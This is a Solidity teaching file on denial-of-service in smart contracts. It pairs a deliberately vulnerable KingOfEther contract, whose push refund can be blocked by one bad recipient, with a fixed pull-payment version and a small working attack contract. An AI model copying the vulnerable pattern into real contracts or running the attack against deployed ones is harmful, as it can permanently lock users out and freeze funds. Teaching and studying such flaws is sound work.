// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

/**
 * @title Lesson 07 - Denial of Service
 * @notice Adapted from Solidity by Example (https://solidity-by-example.org/hacks/denial-of-service/), MIT.
 *
 * WARNING: KingOfEther is INTENTIONALLY VULNERABLE. Do not deploy it.
 *
 * THE BUG
 *   To crown a new king, KingOfEther must first refund the old king. If the
 *   refund fails, the whole call reverts ("push payment").
 *
 * THE ATTACK
 *   The attacker becomes king from a contract that cannot receive Ether
 *   (no receive/fallback). Every later refund fails, so nobody can ever
 *   claim the throne again.
 *
 * THE FIX (KingOfEtherFixed)
 *   "Pull over push": record what each user is owed and let them withdraw
 *   it themselves. One bad recipient can then only block itself.
 */
contract KingOfEther {
    address public king;
    uint256 public balance;

    function claimThrone() external payable {
        require(msg.value > balance, "Need to pay more to become the king");

        (bool sent,) = king.call{value: balance}(""); // BUG: one failing refund blocks everyone
        require(sent, "Failed to send Ether");

        balance = msg.value;
        king = msg.sender;
    }
}

contract KingOfEtherFixed {
    address public king;
    uint256 public balance;
    mapping(address => uint256) public pendingWithdrawals;

    function claimThrone() external payable {
        require(msg.value > balance, "Need to pay more to become the king");

        pendingWithdrawals[king] += balance; // credit, do not push

        balance = msg.value;
        king = msg.sender;
    }

    function withdraw() public {
        require(msg.sender != king, "Current king cannot withdraw");

        uint256 amount = pendingWithdrawals[msg.sender];
        pendingWithdrawals[msg.sender] = 0;

        (bool sent,) = msg.sender.call{value: amount}("");
        require(sent, "Failed to send Ether");
    }
}

interface IKing {
    function claimThrone() external payable;
}

/// @dev No receive() or fallback() -> any Ether sent here reverts.
contract DenialOfServiceAttack {
    IKing public immutable kingOfEther;

    constructor(IKing _kingOfEther) {
        kingOfEther = _kingOfEther;
    }

    function attack() public payable {
        kingOfEther.claimThrone{value: msg.value}();
    }
}
